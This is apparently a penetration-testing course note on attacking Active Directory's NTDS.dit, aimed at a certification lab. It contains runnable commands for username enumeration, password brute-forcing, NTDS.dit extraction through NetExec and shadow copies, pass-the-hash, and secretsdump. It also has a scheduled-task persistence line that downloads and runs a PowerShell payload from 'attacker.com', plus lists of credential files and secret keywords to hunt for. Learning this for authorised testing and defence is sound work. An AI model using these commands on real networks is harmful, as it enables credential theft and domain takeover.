```markdown
---
tags:
  - cpts
  - penetration-testing
  - active-directory-attacks
date: "2023-10-15"
status: complete
difficulty: advanced
---

# Active Directory NTDS.dit Attacks

> **🎯 Objective:** Understand and execute attacks on the NTDS.dit file in an Active Directory environment.

---

## 📋 Overview

**NTDS.dit** (NT Directory Services Directory Information Tree) is a critical file within an Active Directory domain. It contains:
- Every domain user's password hash
- Group memberships and permissions
- Kerberos keys and authentication data
- Complete domain schema information

> **"If this file can be captured, we could potentially compromise every account on the domain."**

## 🏗️ Active Directory Authentication Architecture

### Domain Authentication Flow
```
User Login → LSASS.exe → Authentication Packages → NTLM/Kerberos → AD Directory Services
```

### Key Points
- Domain-joined systems authenticate against a Domain Controller, not local SAM.
- Local accounts are still accessible with `hostname\username` or `.\username`.
- **NTDS.dit location**: `%systemroot%\ntds\NTDS.dit` (usually `C:\Windows\NTDS\NTDS.dit`).

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# OSINT for employee discovery
"@inlanefreight.com" site:linkedin.com
"inlanefreight.com filetype:pdf"
site:inlanefreight.com "directory" OR "staff" OR "employees"

# Generate username variations with Username Anarchy
git clone https://github.com/urbanadventurer/username-anarchy.git
cd username-anarchy
./username-anarchy John Marston > usernames.txt

# Manual creation of targeted list
cat > usernames.txt << EOF
jmarston
john.marston
marston.john
cjohnson
carol.johnson
johnson.carol
jstapleton
jennifer.stapleton
stapleton.jennifer
EOF
```

### Service-Specific Enumeration
```bash
# Username enumeration with Kerbrute
wget -q https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64 -O kerbrute
chmod +x kerbrute

./kerbrute userenum -d ILF.local --dc 10.129.202.85 usernames.txt
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak passwords | Compromised accounts | High |
| Misconfigured services | Unauthorized access | Medium |
| Missing NTLM restrictions | Kerberos attacks | Critical |

### Misconfiguration Checklist
- [ ] Ensure strong password policies are enforced.
- [ ] Disable unnecessary SMB and RDP services.
- [ ] Configure NTLM restrictions to prevent downgrade attacks.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Username Enumeration with Kerbrute
```bash
# Enumerate valid usernames
./kerbrute userenum -d ILF.local --dc 10.129.202.85 usernames.txt
```

### Attack Vector 2: Password Attacks Against Active Directory
```bash
# Brute force single user with NetExec
netexec smb 10.129.202.85 -u jmarston -p /usr/share/wordlists/fasttrack.txt -d ILF.local

# Kerbrute password attacks
./kerbrute bruteuser -d ILF.local --dc 10.129.202.85 /usr/share/wordlists/fasttrack.txt jmarston
```

### Attack Vector 3: NTDS.dit Extraction Methods
```bash
# NetExec ntdsutil module (fastest)
netexec smb 10.129.202.85 -u jmarston -p 'P@ssword!' -d ILF.local -M ntdsutil

# Manual VSS method
evil-winrm -i 10.129.202.85 -u jmarston -p 'P@ssword!'
vssadmin CREATE SHADOW /For=C:
cmd.exe /c copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\Windows\NTDS\NTDS.dit" C:\temp\NTDS.dit
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Pass-the-Hash attacks
evil-winrm -i TARGET_IP -u Administrator -H NTHASH
python3 psexec.py -hashes :NTHASH Administrator@TARGET_IP
```

### Persistence & Lateral Movement
```bash
# Create a scheduled task for persistence
schtasks /create /tn "UpdateCheck" /tr "powershell.exe -nop -w hidden -c 'IEX (New-Object Net.WebClient).DownloadString(\"http://attacker.com/payload.ps1\")'" /sc daily /ru SYSTEM

# Lateral movement with Impacket
python3 secretsdump.py ILF.local/USER:PASS@TARGET_IP -just-dc-ntlm
```

---

## 🗺️ Exam Mental Model

```text
Active Directory NTDS.dit Attacks
├── Discovery & Enumeration
│   ├── OSINT for employee discovery
│   ├── Username enumeration with Kerbrute
│   └── Password attacks with NetExec and Kerbrute
└── Exploitation
    ├── NTDS.dit extraction methods (NetExec, VSS)
    └── Post-exploitation: Pass-the-Hash, persistence & lateral movement
```

> [!SUCCESS] Active Directory NTDS.dit Rule of Thumb
> Always prioritize OSINT and username enumeration before attempting password attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Username Enumeration | Monitor Kerberos traffic for unusual patterns | Implement strong password policies, enable account lockout |
| Password Attacks | Use tools like BloodHound to identify weak passwords | Enable multi-factor authentication (MFA), enforce complex password requirements |
| NTDS.dit Extraction | Monitor file system changes and shadow copy creation | Regularly back up NTDS.dit and restrict access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. OSINT drives success - Real employee names lead to valid usernames.
> 2. Username enumeration first - Validate targets before password attacks.
> 3. NTDS.dit = domain ownership - Every account's hash in one file.
> 4. NetExec ntdsutil - Fastest extraction method.
> 5. VSS understanding - Manual method for deeper control.
> 6. Pass-the-Hash - Use hashes when cracking fails.
> 7. Complete methodology - From OSINT to domain compromise.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberos Attacks]]
- [[Impacket Usage]]

---

## 🧪 Practice

- [ ] HTB Room: Password Attacks
- [ ] CTF Challenge: NTDS.dit Extraction
- [ ] Reproduce exploit manually without tools
```